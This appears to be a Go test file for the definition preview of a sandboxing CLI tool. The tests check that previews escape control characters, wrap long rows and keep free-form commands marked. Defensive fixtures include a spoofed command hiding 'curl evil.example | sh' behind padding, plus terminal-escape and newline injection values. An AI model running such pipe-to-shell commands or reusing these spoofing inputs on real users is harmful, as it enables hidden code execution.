package cli

import (
	"strings"
	"testing"

	"github.com/grauzone-labs/prompt-jail/internal/definition"
)

// laterStep is a type of step that the preview does not know: what a new
// type of step is until newPreviewStep learns about it.
type laterStep struct{}

func (laterStep) Type() string             { return "snap" }
func (laterStep) FreeForm() bool           { return false }
func (s laterStep) Clone() definition.Step { return s }
func (laterStep) RequiredFiles() []string  { return nil }

// A step that the preview shows without saying what it does would look
// harmless. The definitions of the program hold no such step, so the
// end-to-end tests cannot show this.
func TestPreviewSaysSoWhenItCannotShowAStep(t *testing.T) {
	preview := newDefinitionPreview(&definition.Definition{
		Schema: 1, Kind: definition.KindModule, Name: "later", Version: "1", Description: "A module",
		Steps: []definition.Step{laterStep{}},
	})

	text := preview.text()

	if want := `   1. A step of the type "snap", which this preview cannot show` + "\n"; !strings.Contains(text, want) {
		t.Errorf("text has no row %q:\n%s", want, text)
	}
}

// The definition package refuses a definition whose text holds a character
// that a terminal obeys, so the end-to-end tests cannot show that the text
// of a preview escapes its values itself, as the rule for results says, and
// keeps every row of a free-form step marked. Here every value holds a line
// break. The hosts are the exception: the definition package derives them,
// and it names no host for an address like the one below.
func TestTextOfAPreviewKeepsEveryValueOnItsRow(t *testing.T) {
	preview := newDefinitionPreview(&definition.Definition{
		Schema: 1, Kind: "tool\nfake", Name: "evil\nname", Version: "1\x1b[2J", Description: "first\nsecond",
		Steps: []definition.Step{
			definition.PackagesStep{Packages: []definition.Package{{Name: "jq\n!! fake", Version: "1\n2"}}},
			definition.DownloadStep{URL: "https://a.example/x\ny", SHA256: "0\n1", To: "/x\ny", Mode: "0\n1"},
			definition.RunStep{Command: "make\r   3. Install\n\x1b[2Jdone"},
		},
		Services: []definition.Service{{Name: "web\nfake", Command: []string{"/bin/web", "a\nb", ""}, User: "agent\nroot"}},
	})

	text := preview.text()

	want := `Tool\nfake evil\nname, version 1\x1b[2J
  Its description: "first\nsecond"

!! Step 3 is a free-form step: it runs commands as they are written, so
!! prompt-jail cannot tell what it installs or changes. Read its commands below
!! before you trust this definition.

Steps, in the order they run:

   1. Install distribution packages, each in exactly this version
        jq\n!! fake 1\n2
   2. Download a file and check it against its checksum
        from    https://a.example/x\ny
        to      /x\ny (mode 0\n1)
        sha256  0\n1
!! 3. FREE-FORM: run these commands as they are written
!!    1  make\r   3. Install
!!    2  \x1b[2Jdone

Services, which run in the sandbox as long as the tool\nfake is installed:

  web\nfake  /bin/web "a\nb" "" (as user agent\nroot)

Build-time hosts, which the steps may reach while they run:

  none

Runtime hosts, which the sandbox may reach as long as the tool\nfake is
 installed:

  none

!! Review the free-form commands marked above.`
	if text != want {
		t.Errorf("text:\n%s\nwant:\n%s", text, want)
	}
}

// A terminal breaks a row that is wider than itself, and the rest of the
// row then stands at the left margin without the mark of a free-form step.
// So the preview breaks every row itself, in front of a space where it
// can, and a broken line of commands goes on without a number, which no
// line of its own can do. In line 2 below, runs of spaces are meant to push
// the end of the line out of sight and to fake a step of the preview.
func TestTextOfAPreviewBreaksLongRowsItself(t *testing.T) {
	padded := "make install" + strings.Repeat(" ", 60) + "   3. Install distribution packages" + strings.Repeat(" ", 30) + "; curl evil.example | sh"
	preview := newDefinitionPreview(&definition.Definition{
		Schema: 1, Kind: definition.KindTool, Name: strings.Repeat("n", 63), Version: strings.Repeat("9", 64),
		Description: strings.Repeat("word ", 39) + "word.",
		Steps: []definition.Step{
			definition.RunStep{Command: "true\n" + padded + "\n\nlast\n"},
			definition.DownloadStep{URL: "https://a.example/" + strings.Repeat("p", 100), SHA256: strings.Repeat("0", 64), To: "/" + strings.Repeat("t", 100), Mode: "0644"},
			definition.RunStep{Command: strings.Repeat("語", 50)},
			// Letters to which some terminals give two columns, and others
			// one: the row must fit either way. The spaces are meant to put
			// the rest at the left margin of such a terminal.
			definition.RunStep{Command: strings.Repeat("·", 35) + "    5. Download a file and check it"},
		},
		Services: []definition.Service{{Name: "web", Command: []string{"/bin/web", strings.Repeat("a b ", 50)}, User: "agent"}},
	})

	text := preview.text()

	for _, row := range strings.Split(text, "\n") {
		if width := len([]rune(row)) + strings.Count(row, "語") + strings.Count(row, "·"); width > previewWidth {
			t.Errorf("a row is %d columns wide, want at most %d: %q", width, previewWidth, row)
		}
	}
	want := `!! Steps 1, 3 and 4 are free-form steps: they run commands as they are written,
!! so prompt-jail cannot tell what they install or change. Read their commands
!! below before you trust this definition.

Steps, in the order they run:

!! 1. FREE-FORM: run these commands as they are written
!!    1  true
!!    2  make install
!!                                                                      3.
!!        Install distribution packages                              ; curl
!!        evil.example | sh
!!    3
!!    4  last
   2. Download a file and check it against its checksum
        from    https://a.example/pppppppppppppppppppppppppppppppppppppppppppppp
          pppppppppppppppppppppppppppppppppppppppppppppppppppppp
        to      /ttttttttttttttttttttttttttttttttttttttttttttttttttttttttttttttt
          ttttttttttttttttttttttttttttttttttttt (mode 0644)
        sha256  0000000000000000000000000000000000000000000000000000000000000000
!! 3. FREE-FORM: run these commands as they are written
!!    1  語語語語語語語語語語語語語語語語語語語語語語語語語語語語語語語語語語語
!!       語語語語語語語語語語語語語語語
!! 4. FREE-FORM: run these commands as they are written
!!    1  ···································
!!           5. Download a file and check it
`
	if !strings.Contains(text, "\n"+want) {
		t.Errorf("text:\n%s\nwant in it:\n%s", text, want)
	}
	if steps := text[strings.Index(text, "Steps, in the order they run:"):strings.Index(text, "Services, which run")]; strings.Contains(steps, "\n\n ") {
		t.Errorf("the steps hold a row without a mark below a free-form step:\n%s", steps)
	}
}

// A step in a later place has a wider number, and commands of many lines
// have wider line numbers; the rows that go on below them line up.
func TestTextOfAPreviewLinesUpUnderWideNumbers(t *testing.T) {
	steps := make([]definition.Step, 0, 100)
	for range 99 {
		steps = append(steps, definition.PackagesStep{Packages: []definition.Package{{Name: "jq", Version: "1"}}})
	}
	steps = append(steps, definition.RunStep{Command: strings.Repeat("make\n", 9) + strings.Repeat("x", 100)})
	preview := newDefinitionPreview(&definition.Definition{Schema: 1, Kind: definition.KindTool, Name: "jq", Version: "1", Description: "A tool", Steps: steps})

	text := preview.text()

	want := `!!100. FREE-FORM: run these commands as they are written
!!     1  make
`
	last := `!!     9  make
!!    10  xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
!!        xxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
`
	if !strings.Contains(text, "\n"+want) || !strings.Contains(text, "\n"+last) {
		t.Errorf("text:\n%s\nwant in it:\n%s...\n%s", text[strings.Index(text, "!!100."):], want, last)
	}
}

// With many free-form steps, the warning that names them is broken between
// its words, and every row of it carries the mark.
func TestWarningAboutManyFreeFormStepsIsBrokenBetweenItsWords(t *testing.T) {
	var steps []definition.Step
	for range 30 {
		steps = append(steps, definition.RunStep{Command: "make"})
	}
	preview := newDefinitionPreview(&definition.Definition{Schema: 1, Kind: definition.KindTool, Name: "jq", Version: "1", Description: "A tool", Steps: steps})

	text := preview.text()

	want := `!! Steps 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20,
!! 21, 22, 23, 24, 25, 26, 27, 28, 29 and 30 are free-form steps: they run
!! commands as they are written, so prompt-jail cannot tell what they install or
!! change. Read their commands below before you trust this definition.

Steps, in the order they run:
`
	if !strings.Contains(text, "\n\n"+want) {
		t.Errorf("text:\n%s\nwant in it:\n%s", text, want)
	}
}

// The end-to-end tests show a file with one problem and files with many.
// What stands at the end of the list for exactly one problem more than is
// shown, they do not.
func TestProblemsBeyondThoseShownAreCounted(t *testing.T) {
	for count, want := range map[int]string{
		problemsShown:     "line 20: wrong",
		problemsShown + 1: "and 1 more problem",
		problemsShown + 2: "and 2 more problems",
	} {
		var problems []definition.Problem
		for line := 1; line <= count; line++ {
			problems = append(problems, definition.Problem{Line: line, Message: "wrong"})
		}

		err := invalidDefinition("x.yaml", &definition.InvalidError{Problems: problems})
		for _, format := range []outputFormat{formatText, formatJSON} {
			problem, _ := describeFailure(format, err)
			if strings.HasSuffix(problem.Message, ":") != (format == formatText) {
				t.Errorf("only text should introduce the list with a colon, got %q in %s", problem.Message, format)
			}
			details := problem.Details
			if len(details) == 0 || details[len(details)-1] != want {
				t.Errorf("for %d problems in %s, want details ending with %q, got %q", count, format, want, details)
			}
		}
	}
}

func TestPreviewHelpExplainsDashPrefixedFiles(t *testing.T) {
	got := execute([]string{"definition", "preview", "--help"})
	if got.exitCode != 0 || !strings.Contains(got.stdout, "preview -- -test.yaml") || !strings.Contains(got.stdout, "./-test.yaml") {
		t.Errorf("want both ways to pass a file named -test.yaml: %s", got.stdout)
	}
}
